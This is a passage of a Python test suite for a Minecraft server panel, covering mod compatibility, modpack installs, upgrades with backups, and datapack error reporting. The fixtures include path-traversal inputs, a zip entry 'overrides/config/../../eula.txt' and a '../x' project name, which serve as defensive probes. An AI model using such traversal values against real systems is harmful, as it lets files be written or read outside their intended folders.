            with zipfile.ZipFile(data, "a") as z:
                for i, java in enumerate(javas):
                    z.writestr(f"a/B{i}.class", b"\xca\xfe\xba\xbe\0\0" + (java + 44).to_bytes(2, "big") + b"rest")
            return data
        for javas, runs, bad in (((21, 21), 17, True), ((8, 21), 17, False), ((21,), 21, False), ((21,), None, False), ((), 8, False)):
            found = compat.problems([("late.jar", compat.scan(made(*javas)))], "26.4", "0.20", runs)
            self.assertEqual([p["text"] for p in found], ["Late needs java 21, and this server runs on java 17"] if bad else [], (javas, runs))

    def test_parts_inside_a_mod(self):
        """Fabric leaves out what doesn't fit inside a mod, unless something asks for it."""
        def inner(ident, **more):
            return compat.scan(io.BytesIO(self.mod(ident, "1", **more)))
        def said(inside, **more):
            return [p["id"] for p in compat.problems([("big.jar", {**inner("big", **more), "inside": inside})], "26.4", "0.20", None)]
        self.assertEqual(said([inner("old", depends={"minecraft": "26.1"}), inner("new", depends={"minecraft": "26.4", "java": ">=17"})]), [])
        self.assertEqual(said([inner("extra", depends={"other": "*"})]), [])
        self.assertEqual(said([inner("extra", depends={"other": "*"})], depends={"extra": "*"}), ["other"])
        self.assertEqual(said([inner("screens", environment="client")], depends={"screens": "*"}), [])  # Fabric API has some of those

    def test_finding_something_new(self):
        status, found = self.updates("find", kind="mods", text="")
        self.assertEqual((status, found["more"], found["game"]), (200, True, "26.4"), found)
        self.assertEqual([(i["id"], i["friends"], i["have"]) for i in found["items"]],
                         [("lithium", "free", True), ("maps", "none", False), ("trees", "all", False), ("minimap", "own", False)])
        asked = next(a for a in self.asked if isinstance(a, dict) and "facets" in a)
        self.assertEqual((asked["index"], asked["query"]), ("downloads", ""))
        self.assertIn(["versions:26.4"], json.loads(asked["facets"]))
        self.assertIn(["categories:fabric"], json.loads(asked["facets"]))
        self.assertEqual(self.updates("find", kind="mods", text="nothing", easy=True)[1]["items"], [])
        self.assertIn(["client_side!=required"], json.loads(self.asked[-1]["facets"]))
        found = self.updates("find", kind="mods", text="https://modrinth.com/mod/maps/versions")[1]
        self.assertEqual([i["id"] for i in found["items"]], ["maps"])
        self.assertIn("modpack", self.updates("find", kind="mods", text="https://modrinth.com/modpack/big")[1]["error"])
        self.assertIn("check the link", self.updates("find", kind="mods", text="modrinth.com/mod/gone")[1]["error"])
        for bad in ({"kind": "server"}, {"kind": "mods", "text": 5}, {"kind": "mods", "from": -1}, {"kind": "mods", "from": "x"}, {}):
            self.assertNotEqual(self.updates("find", **bad)[0], 200, bad)
        self.assertEqual(self.extras()["pending"], [])

    def test_pictures_come_through_the_panel(self):
        self.updates("find", kind="mods", text="")
        self.assertEqual(self.ask("/api/minecraft/picture?project=lithium")[0], 200)
        for bad in ("maps", "minimap", "gone", "../x", "a"):  # not a picture, from somewhere else, not there, not a name
            self.assertNotEqual(self.ask("/api/minecraft/picture?project=" + bad)[0], 200, bad)

    def test_adding_something_found_brings_what_it_needs(self):
        status, reply = self.updates("take", kind="mods", id="maps")
        self.assertEqual((status, reply.get("took")), (200, ["Maps", "Needed"]), reply)
        self.assertEqual([(c["do"], c["file"], c["info"]["name"]) for c in reply["pending"]], [("add", "needed-1.jar", "Needed"), ("add", "maps-1.jar", "Maps")])
        self.assertEqual(self.mods(), ["lithium-1.jar", "spark.jar"])  # nothing goes in before the restart

    def test_adding_all_of_it_or_nothing(self):
        self.maps_served = b"something else" * 9
        self.assertNotEqual(self.updates("take", kind="mods", id="maps")[0], 200)
        self.assertEqual(self.extras()["pending"], [])
        self.maps_served, self.maps_needs = None, [("late", "required")]
        self.assertIn("Maps needs Late, and there's none for minecraft 26.4", self.updates("take", kind="mods", id="maps")[1]["error"])
        self.maps_needs = [("lithium", "incompatible")]
        self.assertIn("Maps doesn't work together with Lithium", self.updates("take", kind="mods", id="maps")[1]["error"])
        self.assertIn("there's no Late for minecraft", self.updates("take", kind="mods", id="late")[1]["error"])
        self.assertEqual(self.extras()["pending"], [])

    def test_clashes_and_wrong_versions(self):
        self.send("mods", "a.jar", self.mod("a", "1", breaks={"spark": "*"}))
        self.send("mods", "b.jar", self.mod("b", "1", depends={"minecraft": ">=27"}))
        self.send("mods", "c.jar", self.mod("c", "1", depends={"minecraft": ">=27"}, environment="client"))
        self.assertEqual(sorted((p["file"], p["kind"]) for p in self.extras()["problems"]), [("a.jar", "breaks"), ("b.jar", "version")])
        self.do("off", kind="mods", file="spark.jar")
        self.do("cancel", kind="mods", file="b.jar")
        self.assertEqual(self.extras()["problems"], [])

    def test_what_already_runs_is_never_a_problem(self):
        self.file("mods/odd.jar", self.mod("odd", "1", depends={"ghost": "*"}))
        self.do("off", kind="mods", file="spark.jar")
        self.assertEqual(self.extras()["problems"], [])

    def test_upgrade(self):
        self.updates("check")
        self.assertEqual(self.extras()["upgrade"], "26.4.1")
        self.assertEqual(self.prepare(version="26.4.1")["step"], "ready")
        found = self.extras()
        self.assertEqual((found["next"]["version"], found["next"]["mode"], found["next"]["unlisted"], found["upgrade"]), ("26.4.1", "modded", ["Spark"], None))
        self.assertIn("lithium-2.jar", [c["file"] for c in found["pending"]])
        self.assertIn("26.4-", self.command().stdout)  # nothing has changed yet
        job = self.apply_now()
        self.assertEqual(job["step"], "done")
        self.assertEqual([(s["id"], s["state"]) for s in job["steps"]], [(s, "done") for s in ("backup", "copy", "boot", "restart", "starting")])
        self.assertTrue(all(s["seconds"] >= 1 and s["expect"] is None for s in job["steps"]))  # nothing ran twice yet
        self.assertIn("-Xmx5G -jar fabric-server-mc.26.4.1-loader.0.20.1-launcher.1.1.2.jar nogui", self.command().stdout)
        self.assertEqual(self.mods(), ["lithium-2.jar", "spark.jar"])
        with open(f"{self.base}/jdk/bin/ran") as f:
            ran = f.read()
        self.assertIn("-Xmx2G -jar fabric-server-mc.26.4.1-", ran)
        self.assertIn(f"in {self.base}/panel-test/copy/server with lithium-2.jar", ran)
        self.assertFalse(os.path.exists(f"{self.base}/panel-test/copy"))
        self.assertEqual(len(os.listdir(f"{self.base}/kept-backups")), 2)
        found = self.extras()
        self.assertEqual((found["next"], found["pending"], found["undo"]), (None, [], False))
        self.assertEqual(self.prepare(version="26.3")["step"], "failed")  # no going back

    def test_a_failed_test_start_changes_nothing(self):
        self.send("mods", "bad.jar", self.mod("bad", "1"))
        self.prepare(version="26.4.1")
        job = self.apply_now()
        self.assertIn("Mod Bad needs Good", job["error"])
        self.assertEqual([s["state"] for s in job["steps"]], ["done", "done", "failed", "todo", "todo"])
        self.assertFalse(self.ran("restart minecraft.service"))
        self.assertFalse(self.ran("stop minecraft.service"))
        self.assertEqual(self.mods(), ["lithium-1.jar", "spark.jar"])
        self.assertIn("26.4-", self.command().stdout)
        self.assertEqual(self.do("cancel", kind="mods", file="bad.jar")[0], 200)
        self.assertEqual(self.apply_now()["step"], "done")

    def log(self, name, text):
        with open(f"{self.base}/jdk/bin/{name}.log", "w") as f:
            f.write(text)

    def test_a_datapack_with_problems_is_named(self):
        # These lines are from a real 26.4.1 server with packs that were broken on purpose.
        tag = ("[15:34:58] [Worker-Main-1/ERROR]: Couldn't load tag badtag:a as it is missing following references: "
               "minecraft:not_a_block (from file/old tag v1.0.0 (MC 26.4).zip)\n")
        self.log("hurt", tag + "[15:34:59] [ServerMain/ERROR]: Failed to load function badfn:a\njava.util.concurrent.CompletionException: "
                 "java.lang.IllegalArgumentException: Whilst parsing command on line 2\n"
                 "[15:34:59] [ServerMain/ERROR]: Couldn't load tag c:x as it is missing following references: c:y (from some-mod)\n")
        os.makedirs(f"{self.base}/server/myworld/datapacks")
        self.file("myworld/datapacks/old tag v1.0.0 (MC 26.4).zip", self.pack())
        self.file("logs/latest.log", "nothing here\n")
        with gzip.open(f"{self.base}/server/logs/2026-01-01-1.log.gz", "wt") as f:
            f.write(tag + "[1:2:3] [Server thread/INFO]: Starting minecraft server version 26.4\n")
        name = "hurt v1.0.0 (MC 26.4).zip"
        self.send("datapacks", name, zipped(**{"pack.mcmeta": "{}", "data/badfn/function/a.mcfunction": "nonsense"}))
        job = self.apply_now()
        self.assertEqual(job["step"], "failed")
        self.assertIn(f"{name}: function badfn:a can't be read", job["error"])
        self.assertNotIn("old tag", job["error"])  # it was like that already
        self.assertFalse(self.ran("restart minecraft.service"))
        test = self.extras()["test"]
        self.assertEqual((test["up"], test["packs"]), (True, {name: ["function badfn:a can't be read"]}))
        self.do("off", kind="mods", file="spark.jar")
        self.assertEqual(self.do("allow")[0], 409)  # not what was tested
        self.do("cancel", kind="mods", file="spark.jar")
        self.assertEqual(self.do("allow")[0], 200)
        job = self.apply_now()
        self.assertEqual((job["step"], [s["id"] for s in job["steps"]]), ("done", ["restart", "starting"]))

    def test_a_datapack_that_stops_minecraft(self):
        name = "stops v1.0.0 (MC 26.4).zip"
        self.log("stops", f"""[15:34:49] [Worker-Main-4/ERROR]: Registry loading errors:
> Errors in registry minecraft:worldgen/biome:
>> Errors in element badgen:a:
java.lang.IllegalStateException: Failed to parse badgen:a from pack file/{name}
\tat net.minecraft.resources.RegistryLoadTask$PendingRegistration.loadFromResource(RegistryLoadTask.java:112)
Caused by: java.lang.IllegalStateException: No key features
[15:34:49] [ServerMain/WARN]: Failed to load datapacks, can't proceed with server load. You can either fix your datapacks or reset to vanilla with --safeMode
""")
        self.send("datapacks", name, self.pack())
        self.assertEqual(self.send("datapacks", "x.zip", zipped(**{name.replace("26.4", "26.5"): self.pack()}))[1]["bundle"]["added"],
                         [name.replace("26.4", "26.5")])  # the same files, but marked for a newer minecraft
        self.send("datapacks", name, self.pack())
        self.assertIn(f"a datapack stops minecraft from starting. {name}: biome badgen:a can't be read.", self.apply_now()["error"])
        self.assertEqual(self.do("allow")[0], 409)
        self.assertFalse(self.ran("restart minecraft.service"))

    def test_packs_for_an_older_minecraft(self):
        os.makedirs(f"{self.base}/server/myworld/datapacks")
        for name in ("a v1.0.0 (MC 26.3).zip", "b v1.0.0 (MC 26.4).zip", "c v1.0.0 (MC 1.21.x).zip", "own.zip"):
            self.file(f"myworld/datapacks/{name}", self.pack(name))
        self.updates("check")
        self.assertEqual(self.extras()["behind"], {"game": "26.4.1", "files": ["a v1.0.0 (MC 26.3).zip", "c v1.0.0 (MC 1.21.x).zip"]})
        self.send("datapacks", "a v1.0.1 (MC 26.4).zip", self.pack("new"))
        self.do("off", kind="datapacks", file="c v1.0.0 (MC 1.21.x).zip")
        self.assertEqual(self.extras()["behind"]["files"], [])

    def test_an_upgrade_that_does_not_come_back_restores_the_backup(self):
        self.prepare(version="26.4.1")
        self.hooks(restart=f"echo changed > {self.base}/server/myworld/level.dat; echo failed > {self.dir}/active")
        job = self.apply_now()
        self.assertIn("back how it was", job["error"])
        self.assertEqual([(s["id"], s["state"]) for s in job["steps"]][-2:], [("starting", "failed"), ("undo", "done")])
        self.assertEqual(self.file("myworld/level.dat"), "x")
        self.assertIn("26.4-", self.command().stdout)
        self.assertEqual(self.mods(), ["lithium-1.jar", "spark.jar"])
        with open(f"{self.dir}/active") as f:
            self.assertEqual(f.read(), "active\n")

    def test_too_little_memory_stops_the_server_for_the_test(self):
        with open(os.path.join(self.dir, "config")) as f:
            config = json.load(f)
        config["servers"][0]["test_memory"] = 2 ** 60
        self.put("config", json.dumps(config))
        self.stop()
        self.launch()
        self.send("mods", "bad.jar", self.mod("bad", "1"))
        self.assertIn("test start failed", self.apply_now()["error"])
        self.assertTrue(self.ran("stop minecraft.service"))
        with open(f"{self.dir}/active") as f:
            self.assertEqual(f.read(), "active\n")  # and it's back on

    def test_enough_memory_leaves_the_server_on(self):
        with open(os.path.join(self.dir, "config")) as f:
            config = json.load(f)
        config["servers"][0]["test_memory"] = 20_000_000
        self.put("config", json.dumps(config))
        self.stop()
        self.launch()
        self.send("mods", "bad.jar", self.mod("bad", "1"))
        self.assertIn("test start failed", self.apply_now()["error"])
        self.assertFalse(self.ran("stop minecraft.service"))

    def test_modes(self):
        os.makedirs(f"{self.base}/server/myworld/datapacks")
        self.assertEqual(self.prepare(mode="plain")["step"], "ready")
        self.assertEqual(self.extras()["pending"], [])
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertIn("-jar .fabric/server/26.4-server.jar nogui --safeMode", self.command().stdout)
        self.assertEqual(self.mods(), ["lithium-1.jar", "spark.jar"])  # still there
        self.prepare(mode="datapacks")
        self.assertEqual(self.extras()["next"]["mode"], "datapacks")
        self.prepare(mode="plain")  # changed their mind
        self.assertIsNone(self.extras()["next"])
        self.prepare(mode="modded")
        self.do("clear")
        self.assertIsNone(self.extras()["next"])
        self.prepare(mode="modded")
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertIn(LAUNCHER, self.command().stdout)

    def test_neoforge_and_back(self):
        self.neo_mod = self.served = neoforge_mod("lithium", "9", [("neoforge", "required", "[26.4,)", "BOTH"), ("minecraft", "required", "[26.4,26.5)", "BOTH"), ("shaders", "required", "[1,)", "CLIENT")])
        job = self.prepare(mode="neoforge")
        self.assertEqual(job["step"], "ready", job)
        after = self.extras()
        self.assertEqual({k: after["next"][k] for k in ("version", "mode", "loader", "launcher")},
                         {"version": "26.4", "mode": "neoforge", "loader": "26.4.0.12-beta", "launcher": "neoforge-26.4.0.12-beta-installer.jar"})
        # lithium has a file for neoforge, even an older one. spark has none, so it's turned off
        self.assertEqual(sorted((c["do"], c["file"]) for c in after["pending"]), [("add", "lithium-9.jar"), ("off", "spark.jar"), ("remove", "lithium-1.jar")])
        self.assertEqual(after["problems"], [])
        self.assertIn("made for fabric, and this server runs neoforge", self.send("mods", "other.jar", self.mod("other", "1"))[1]["error"])
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertIn("-Xmx", self.command().stdout)
        self.assertIn(" @libraries/net/neoforged/neoforge/26.4.0.12-beta/unix_args.txt nogui", self.command().stdout)
        self.assertNotIn("-jar", self.command().stdout)
        self.assertEqual(self.extras()["setup"]["mode"], "neoforge")
        self.assertTrue(os.path.isfile(f"{self.base}/server/libraries/net/neoforged/neoforge/26.4.0.12-beta/unix_args.txt"))
        # turning mods off keeps whose they are
        self.assertEqual(self.prepare(mode="datapacks")["step"], "ready")
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertIn("made for fabric", self.send("mods", "other.jar", self.mod("other", "1"))[1]["error"])
        self.neo_mod, self.served = None, self.new
        self.assertEqual(self.prepare(mode="modded")["step"], "ready")
        self.assertEqual(self.extras()["problems"], [])
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertIn(LAUNCHER, self.command().stdout)

    # ---------- modpacks ----------

    def make_pack(self, mods=("clouds", "birds"), extra=(), needs=None, **overrides):
        """A small modpack for an older minecraft, with a mod that's only for the players' own game."""
        self.pack_served = {f"{name}.jar": self.mod(name, "1") for name in mods}
        files = [{"path": f"mods/{name}", "hashes": {"sha512": hashlib.sha512(data).hexdigest()}, "downloads": [f"{self.web}/cdn/skies/{name}"], "fileSize": len(data),
                  "env": {"client": "required", "server": "required"}} for name, data in self.pack_served.items()]
        files.append({"path": "mods/shaders.jar", "hashes": {"sha512": "0" * 128}, "downloads": [f"{self.web}/cdn/skies/shaders.jar"], "fileSize": 5, "env": {"client": "required", "server": "unsupported"}})
        files.extend({**files[-1], "path": path, "env": None} for path in ("shaderpacks/nice v1.zip", "resourcepacks/\u7ea2 [1].zip"))  # real packs list these for servers too
        index = {"formatVersion": 1, "game": "minecraft", "versionId": "1.2", "name": "Skies", "files": [*files, *extra], "dependencies": needs or {"minecraft": "26.3", "fabric-loader": "0.19.0"}}
        self.mrpack = zipped(**{"modrinth.index.json": json.dumps(index), "overrides/config/clouds.json": "{}", "overrides/options.txt": "x", "overrides/server.properties": "motd=theirs",
                              "server-overrides/config/clouds.json": '{"server": 1}', "overrides/skydata/a.txt": "a", **overrides})

    def play(self, pack="skies"):
        status, reply = self.updates("play-modpack", id=pack)
        self.assertEqual(status, 200, reply)
        for _ in range(100):
            job = self.ask("/api/state")[1]["job"]
            if job["step"] in ("ready", "failed"):
                return job
            time.sleep(0.1)
        self.fail(job)

    def tree(self):
        found = {}
        for folder, _, names in os.walk(f"{self.base}/server"):
            for name in names:
                path = os.path.join(folder, name)
                if os.path.relpath(path, f"{self.base}/server").split("/")[0] in ("mods", "config", "skydata", ".classypanel-sets", "options.txt"):
                    with open(path, "rb") as f:
                        found[os.path.relpath(path, f"{self.base}/server")] = f.read()
        return found

    def level(self):
        return next(line[11:] for line in self.file("server.properties").splitlines() if line.startswith("level-name="))

    def test_a_modpack_and_back(self):
        self.make_pack()
        own = self.tree()
        status, offer = self.updates("modpack", id="skies")
        mine = {mod["name"]: (mod["state"], mod["with"]) for mod in offer.pop("mine")}
        self.assertEqual(mine, {"Lithium": ("in", []), "Spark": ("unknown", [])})
        self.assertEqual((status, offer), (200, {"id": "skies", "name": "Skies [Fabric]", "page": "https://modrinth.com/modpack/skies", "version": "1.2", "type": "release", "game": "26.3", "loader": "fabric", "fits": False, "newest": {"version": "1.2", "game": "26.3", "loader": "fabric"}, "other": 1, "mods": [
            {"name": "birds", "version": "", "game": "", "side": "both", "page": None, "have": False, "go": "", "spare": False, "friends": None, "clash": []},
            {"name": "Lithium", "version": "1", "game": "26.4", "side": "both", "page": "https://modrinth.com/mod/lithium", "have": True, "go": "", "spare": False, "friends": "free", "clash": []}]}))
        self.assertIn("doesn't have that version", self.updates("modpack", id="skies", version="0.1")[1]["error"])
        self.assertEqual(self.extras()["packs"], {"list": [], "home": "myworld", "here": []})
        self.assertEqual(self.do("own-mods")[0], 400)
        self.assertEqual(self.play()["step"], "ready")
        after = self.extras()
        self.assertEqual((after["next"]["swap"], after["next"]["version"], after["next"]["loader"], after["next"]["pack"]["name"], after["next"]["pack"]["folders"]), ("new", "26.3", "0.19.0", "Skies [Fabric]", ["skydata"]))
        self.assertEqual([(c["do"], c["kind"], c["file"]) for c in after["pending"]], [("new", "worlds", "Skies")])
        self.assertEqual(self.tree(), own)  # nothing yet
        self.assertEqual(self.do("off", kind="mods", file="spark.jar")[0], 409)
        self.assertEqual(self.do("set-pack")[0], 400)
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertEqual(self.mods(), ["birds.jar", "clouds.jar"])
        self.assertEqual((self.level(), self.file("config/clouds.json"), self.file("skydata/a.txt")), ("Skies", '{"server": 1}', "a"))
        self.assertNotIn("theirs", self.file("server.properties"))
        self.assertFalse(os.path.exists(f"{self.base}/server/options.txt"))
        self.assertIn("mc.26.3-loader.0.19.0", self.command().stdout)
        after = self.extras()
        self.assertEqual({w["name"]: (w["now"], w["pack"]) for w in after["worlds"]}, {"Skies": (True, "Skies [Fabric]"), "myworld": (False, None)})
        self.assertEqual((after["next"], after["pending"], after["upgrade"], after["setup"]["pack"]["version"]), (None, [], None, "1.2"))
        self.assertEqual(self.prepare(version="26.4")["step"], "failed")  # the pack decides that
        self.do("clear")
        self.assertEqual([p["name"] for p in after["packs"]["list"]], ["Skies [Fabric]"])  # also before the game has made its world
        self.file("Skies/level.dat", "x")  # the real game makes these
        # Another world of the same pack is only another world
        self.assertEqual(self.do("world", do="new", name="Second", seed="")[0], 200)
        self.assertEqual(self.apply_now()["step"], "done")
        self.file("Second/level.dat", "x")
        packs = self.extras()["packs"]
        self.assertEqual((packs["home"], [(p["name"], p["on"], p["game"], p["loader"], p["world"], p["worlds"]) for p in packs["list"]]), ("myworld", [("Skies [Fabric]", True, "26.3", "fabric", "Second", 2)]))
        self.assertEqual({mod["name"]: mod["state"] for mod in self.updates("modpack", id="skies", version="1.2")[1]["mine"]}, {name: state for name, (state, _) in mine.items()})  # the owner's own ones, also now
        self.assertEqual({w["name"]: w["pack"] for w in self.extras()["worlds"]}, {"Skies": "Skies [Fabric]", "Second": "Skies [Fabric]", "myworld": None})
        # Back to the owner's own, and it's all as it was
        self.assertEqual(self.do("world", do="use", name="myworld")[1]["next"]["swap"], "back")
        self.do("cancel", kind="worlds", file="myworld")
        self.assertIsNone(self.extras()["next"])
        self.do("world", do="use", name="myworld")
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertEqual({k: v for k, v in self.tree().items() if not k.startswith(".classypanel-sets")}, own)
        self.assertEqual((self.level(), self.extras()["setup"].get("pack")), ("myworld", None))
        self.assertEqual([(p["on"], p["world"]) for p in self.extras()["packs"]["list"]], [(False, "Second")])
        self.assertIn(LAUNCHER, self.command().stdout)
        # Its mods go to the trash with its last world, and come back with it
        kept = glob.glob(f"{self.base}/server/.classypanel-sets/1*")
        self.assertEqual(len(kept), 1)
        self.do("world", do="remove", name="Second")
        self.assertTrue(os.path.isdir(kept[0]))
        self.do("world", do="remove", name="Skies")
        self.assertFalse(os.path.isdir(kept[0]))
        gone = next(t for t in self.extras()["trash"] if t["file"] == "Skies")
        self.assertEqual(self.do("restore", kind="worlds", id=gone["id"])[0], 200)
        self.assertTrue(os.path.isfile(f"{kept[0]}/mods/clouds.jar"))
        self.assertEqual(self.do("world", do="use", name="Skies")[0], 200)
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertEqual((self.level(), self.mods()), ("Skies", ["birds.jar", "clouds.jar"]))

    def test_the_version_numbers_in_a_modpack(self):
        for said, games, plain in (("mc1.21.1-0.15.4-fabric", ["1.21.1"], "0.15.4"), ("v8.0.2-1.20.1-Forge", ["1.20.1"], "8.0.2"), ("1.20-2.16.34-forge", ["1.20.1"], "2.16.34"), ("1.4.3+mc.1.19.2", ["1.19.2"], "1.4.3"),
                                   ("2.3.1+26.3.x", ["26.3"], "2.3.1"), ("2.1.0-beta1+mc26.3", ["26.3"], "2.1.0-beta1"), ("1.20.1-8.29-fabric+forge+neo", ["1.20.1"], "8.29"), ("1.21.1", ["1.21.1"], "1.21.1"),
                                   ("19.27.0.340", ["1.21.1"], "19.27.0.340"), ("", [], "")):
            self.assertEqual(updates.plain_number({"version_number": said, "game_versions": games}), plain, said)
        for file, named in (("smoothchunk-1.20.1-4.1.jar", ("smoothchunk", "4.1")), ("Some_Mod-forge-mc1.20.1-2.0.jar", ("Some_Mod", "2.0")), ("birds.jar", ("birds", "")), ("3dthings-1.0.jar", ("3dthings", "1.0"))):
            self.assertEqual(updates.from_file(file, "1.20.1"), named)

    def test_how_a_modpack_goes_with_your_own_mods(self):
        def mod(ident, server="optional", client="optional", games=("26.3",), kind="mod"):
            return {"id": ident, "slug": ident, "title": ident.title(), "project_type": kind, "server_side": server, "client_side": client, "game_versions": list(games), "loaders": ["fabric"]}
        about = {one["id"]: one for one in (mod("inside"), mod("sharp"), mod("looks", "unsupported"), mod("paint", kind="resourcepack"), mod("fine"), mod("almost"), mod("old", games=("1.20.1",)), mod("rival"), mod("picky"), mod("later"))}
        no = lambda project, version=None: {"project_id": project, "version_id": version, "dependency_type": "incompatible"}  # noqa: E731
        own = {"inside": [], "fine": [no("elsewhere")], "almost": [], "old": [], "rival": [], "picky": [no("inside")], "later": [no("sharp", "another version")]}
        marks = {name: hashlib.sha512(name.encode()).hexdigest() for name in [*own, "home made"]}

        def api(path, body=None):
            if path == "version_files":
                return {marks[name]: {"id": "own " + name, "project_id": name, "dependencies": needs} for name, needs in own.items()}
            what, _, asked = path.partition("?")
            if what in ("projects", "versions"):
                idents = json.loads(urllib.parse.parse_qs(asked)["ids"][0])
                return [about[i] for i in idents if i in about] if what == "projects" else [{"id": i, "project_id": i[2:], "dependencies": [no("rival")] if i == "v sharp" else []} for i in idents]
            if what == "version/P1":
                return {"dependencies": [{"project_id": i, "version_id": "v " + i, "dependency_type": "embedded"} for i in ("inside", "sharp", "looks", "paint")]}
            return [] if "almost" in what else [{}]
        with unittest.mock.patch.object(updates, "api", api), unittest.mock.patch.object(updates, "modpack", lambda *_: {**dict.fromkeys(("name", "page", "version", "type"), "x"), "id": "p", "exact": "P1", "game": "26.3", "loader": "fabric", "fits": False, "newest": {}}):
            found = updates.inside("p", None, list(marks.values()))
        self.assertEqual({name: (found["mine"][mark]["state"], found["mine"][mark]["with"]) for name, mark in marks.items()}, {
            "inside": ("in", []), "fine": ("fits", []), "almost": ("none", []), "old": ("none", []), "rival": ("clash", ["Sharp"]), "picky": ("clash", ["Inside"]), "later": ("fits", []), "home made": ("unknown", [])})
        self.assertEqual([(one["name"], one["side"], one["have"], one["clash"]) for one in found["mods"]], [("Inside", "both", True, ["Picky"]), ("Sharp", "both", False, ["Rival"]), ("Looks", "player", False, [])])
        self.assertEqual(found["other"], 1)

    def bring(self, pack="calm"):
        status, reply = self.updates("modpack-here", id=pack)
        self.assertEqual(status, 200, reply)
        self.wait_for(lambda: self.ask("/api/state")[1]["job"]["step"] in ("ready", "failed"))
        return self.ask("/api/state")[1]["job"]

    def here(self):
        """The modpack in the world that's here, and the changes that wait."""
        found = self.extras()
        return (found["packs"]["here"] or [None])[0], sorted((c["do"], c["file"]) for c in found["pending"])

    def flip(self, do):
        status, reply = self.do("pack-here", do=do, id="calm")
        self.assertEqual(status, 200, reply)
        return self.here()

    def test_a_modpack_in_the_world_you_have(self):
        self.calm = "1"
        offer = self.updates("modpack", id="calm")[1]
        self.assertEqual((offer["fits"], offer["version"], offer["newest"]["version"]), (True, "1", "4"), offer)  # the newest one for this server, and not the newest of all
        self.assertEqual({mod["name"]: mod["go"] for mod in offer["mods"]}, {"Lithium": "", "Maps": "add", "Minimap": "", "Needed": "add"})
        self.assertNotIn("files", offer)
        self.assertEqual(self.do("join-pack")[0], 400)
        new = [("add", "maps-1.jar"), ("add", "needed-1.jar")]
        self.assertEqual(self.bring()["step"], "ready")
        pack, waits = self.here()
        self.assertEqual((waits, pack["fresh"], pack["on"], pack["mods"], pack["brought"]), (new, True, True, 3, 2))
        self.do("clear")  # taken back before the restart, so it was never here
        self.assertEqual(self.here(), (None, []))
        self.bring()
        self.assertEqual(self.flip("cancel"), (None, []))
        self.bring()
        self.assertEqual(self.apply_now()["step"], "done")
        everything = ["lithium-1.jar", "maps-1.jar", "needed-1.jar", "spark.jar"]
        self.assertEqual((self.mods(), self.level()), (everything, "myworld"))
        pack, waits = self.here()
        self.assertEqual(pack, {"id": "calm", "name": "Calm", "version": "1", "page": "https://modrinth.com/modpack/calm", "game": "26.4", "loader": "fabric", "on": True, "will": True, "fresh": False, "from": None,
                                "leaves": False, "mods": 3, "used": 3, "held": [], "brought": 2, "settings": False, "yours": []})
        # One switch for all of it, and back again.
        every = [("off", "lithium-1.jar"), ("off", "maps-1.jar"), ("off", "needed-1.jar")]
        pack, waits = self.flip("off")
        self.assertEqual((waits, pack["on"], pack["will"]), (every, True, False))
        self.assertEqual(self.flip("on")[1], [])
        self.flip("off")
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertEqual(self.mods(), ["lithium-1.jar.disabled", "maps-1.jar.disabled", "needed-1.jar.disabled", "spark.jar"])
        self.assertEqual((self.here()[0]["on"], self.here()[0]["mods"]), (False, 3))
        self.flip("on")
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertEqual(self.mods(), everything)
        # A mod of your own that needs one of them keeps that one on.
        self.send("mods", "mine.jar", self.mod("mine", "1", depends={"needed": "*"}))
        self.assertEqual(self.apply_now()["step"], "done")
        pack, waits = self.flip("off")
        self.assertEqual((waits, pack["will"], pack["held"]), ([("off", "lithium-1.jar"), ("off", "maps-1.jar")], False, ["Needed"]))
        self.assertEqual(self.extras()["problems"], [])
        self.flip("cancel")
        # A newer version of it.
        self.calm = "2"
        self.assertEqual(self.updates("check")[1]["updates"]["packs"], {"calm": "2"})
        self.assertEqual(self.bring()["step"], "ready")
        pack, waits = self.here()
        self.assertEqual((waits, pack["version"], pack["from"]), ([("add", "lithium-2.jar"), ("remove", "lithium-1.jar")], "2", "1"))
        pack, waits = self.flip("cancel")
        self.assertEqual((waits, pack["version"], pack["from"]), ([], "1", None))
        self.bring()
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertEqual((self.here()[0]["version"], self.updates("check")[1]["updates"]["packs"]), ("2", {}))
        # What it brought goes, and the rest stays.
        pack, waits = self.flip("remove")
        self.assertEqual((waits, pack["leaves"], pack["will"]), ([("remove", "maps-1.jar")], True, False))
        self.assertFalse(self.flip("cancel")[0]["leaves"])
        self.flip("remove")
        self.assertEqual(self.apply_now()["step"], "done")
        self.assertEqual((self.mods(), self.here()), (["lithium-2.jar", "mine.jar", "needed-1.jar", "spark.jar"], (None, [])))
        self.assertEqual(self.do("pack-here", do="off", id="calm")[0], 404)

    def calm_pack(self):
        return zipped(**{"modrinth.index.json": "{}", "overrides/options.txt": "x", "overrides/server.properties": "motd=theirs", "overrides/mods/extra.jar": "x", "overrides/config/../../eula.txt": "x", **self.calm_brings})

    def in_config(self):
        """What's in every file in config, and not in the folders next to it."""
        folder, found = f"{self.base}/server/config", {}
        for inner, _, names in os.walk(folder):
            for name in names:
                with open(os.path.join(inner, name)) as f:
                    found[os.path.relpath(os.path.join(inner, name), folder)] = f.read()
        return found

    def test_the_settings_of_a_modpack(self):
        shutil.rmtree(f"{self.base}/server/config", ignore_errors=True)
        os.mkdir(f"{self.base}/server/config")
        mine = {"lithium.properties": "a=mine", "spark.json": "{}"}
        for name, text in mine.items():
            self.file("config/" + name, text)
        self.calm = "1"
        self.calm_brings = {"overrides/config/lithium.properties": "a=general", "server-overrides/config/lithium.properties": "a=calm", "overrides/config/maps/deep/a.json": "[1]", "client-overrides/config/no.json": "1"}
        self.assertEqual(self.bring()["step"], "ready")
        pack, _ = self.here()
        self.assertEqual((pack["settings"], pack["yours"], self.in_config()), (True, ["Lithium"], mine))  # they wait for the restart
        self.flip("cancel")
        self.assertEqual((self.here(), os.listdir(f"{self.base}/server/mods/.classypanel-packs")), ((None, []), []))
        self.bring()
        properties = self.file("server.properties")
        self.assertEqual(self.apply_now()["step"], "done")
        theirs = {"lithium.properties": "a=calm", "maps/deep/a.json": "[1]", "spark.json": "{}"}
